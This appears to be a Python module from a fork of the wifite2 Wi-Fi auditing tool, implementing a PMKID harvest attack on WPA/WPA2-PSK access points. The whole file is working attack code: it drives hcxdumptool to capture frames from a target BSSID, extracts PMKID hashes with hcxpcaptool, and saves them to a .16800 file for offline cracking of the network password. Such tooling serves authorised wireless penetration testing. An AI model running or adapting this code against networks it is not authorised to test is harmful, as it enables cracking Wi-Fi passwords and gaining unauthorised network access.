"""PMKID harvest attack logic.

Ported from wifit3's campaigns/pmkid.py, adapted to wifite2's process-based
model (hcxdumptool + hcxpcaptool via subprocess) instead of native USB frame
injection.

Provides:
- PmkidFail enum: why a PMKID harvest failed
- PMKID harvest attempt structure and result handling
"""

from __future__ import annotations

import enum
import logging
import os
import subprocess
import tempfile
from typing import Optional

from wifite.config import Configuration
from wifite.util.color import Color
from wifite.util.process import Process

logger = logging.getLogger(__name__)


class PmkidFail(enum.Enum):
    """Why a PMKID harvest failed."""
    PMF_REQUIRED = "pmf_required"       # AP only associates protected (802.11w) clients
    PMF_INVALID = "pmf_invalid"         # AP advertises contradictory MFPC/MFPR bits
    NO_PSK_AKM = "no_psk_akm"           # AP offers no PSK AKM to harvest (e.g. SAE-only)
    NO_KDE = "no_kde"                   # M1 arrived but carried no PMKID KDE
    NO_RESPONSE = "no_response"         # never got an M1 (AP stayed silent)
    TOOL_MISSING = "tool_missing"       # hcxdumptool/hcxpcaptool not installed


class PmkidResult:
    """Result of a PMKID capture attempt for a single AP."""
    def __init__(self, bssid: str, essid: Optional[str] = None):
        self.bssid = bssid
        self.essid = essid
        self.fail_reason: Optional[PmkidFail] = None
        self.pmkid: Optional[str] = None  # hex string of 16-byte PMKID
        self.pmkid_file: Optional[str] = None  # path to saved .16800 file
        self.cracked: bool = False
        self.key: Optional[str] = None


def check_tools() -> Optional[PmkidFail]:
    """Check that hcxdumptool and hcxpcaptool are available."""
    from wifite.util.process import Process
    if not Process.exists("hcxdumptool") or not Process.exists("hcxpcaptool"):
        return PmkidFail.TOOL_MISSING
    return None


def capture_pmkid_for_target(bssid: str, essid: Optional[str], interface: str,
                             timeout: int = 30, channel: Optional[int] = None) -> PmkidResult:
    """Capture PMKID for a single target using hcxdumptool + hcxpcaptool.

    Runs a single hcxdumptool process (-F all frequencies), then extracts hashes
    with hcxpcaptool and filters by BSSID.
    """
    result = PmkidResult(bssid, essid)

    tool_fail = check_tools()
    if tool_fail:
        result.fail_reason = tool_fail
        return result

    pcapng_file = Configuration.temp(f"pmkid_{bssid.replace(':', '-')}.pcapng")
    output_file = Configuration.temp(f"pmkid_{bssid.replace(':', '-')}.16800")

    # Clean up any existing files
    for f in (pcapng_file, output_file):
        if os.path.exists(f):
            os.remove(f)

    # Build hcxdumptool command
    cmd = ["hcxdumptool", "-i", interface, "-w", pcapng_file, "-F"]
    if channel:
        cmd.extend(["-c", str(channel)])

    try:
        dumptool = Process(cmd, devnull=True)

        import time
        start = time.time()
        while time.time() - start < timeout:
            if not dumptool.running_time() or dumptool.poll() is not None:
                break
            time.sleep(2)
            # Try to extract hashes periodically
            _try_extract(pcapng_file, output_file, result)
            if result.pmkid:
                break

        dumptool.interrupt()
        _try_extract(pcapng_file, output_file, result)

    except Exception as e:
        logger.error("PMKID capture failed for %s: %s", bssid, e)
        result.fail_reason = PmkidFail.NO_RESPONSE

    # Clean up pcapng
    try:
        if os.path.exists(pcapng_file):
            os.remove(pcapng_file)
    except OSError:
        pass

    return result


def _try_extract(pcapng_file: str, output_file: str, result: PmkidResult) -> None:
    """Try to extract PMKID hashes from pcapng and match by BSSID."""
    from wifite.util.process import Process
    if not os.path.exists(pcapng_file):
        return

    cmd = ["hcxpcaptool", "-z", output_file, pcapng_file]
    proc = Process(cmd, devnull=True)
    proc.wait()

    if not os.path.exists(output_file):
        return

    try:
        with open(output_file, "r") as f:
            content = f.read()
    except OSError:
        return

    # Parse hcxpcaptool output: hash*bssid*station*essid
    target_bssid = result.bssid.lower().replace(":", "")
    for line in content.split("\n"):
        line = line.strip()
        if not line:
            continue
        fields = line.split("*")
        if len(fields) >= 3:
            line_bssid = fields[1].lower().replace(":", "")
            if line_bssid == target_bssid:
                result.pmkid = fields[0]
                # Reconstruct the hash line
                result.pmkid_file = output_file
                return

    # Clean up output file if no match
    try:
        os.remove(output_file)
    except OSError:
        pass
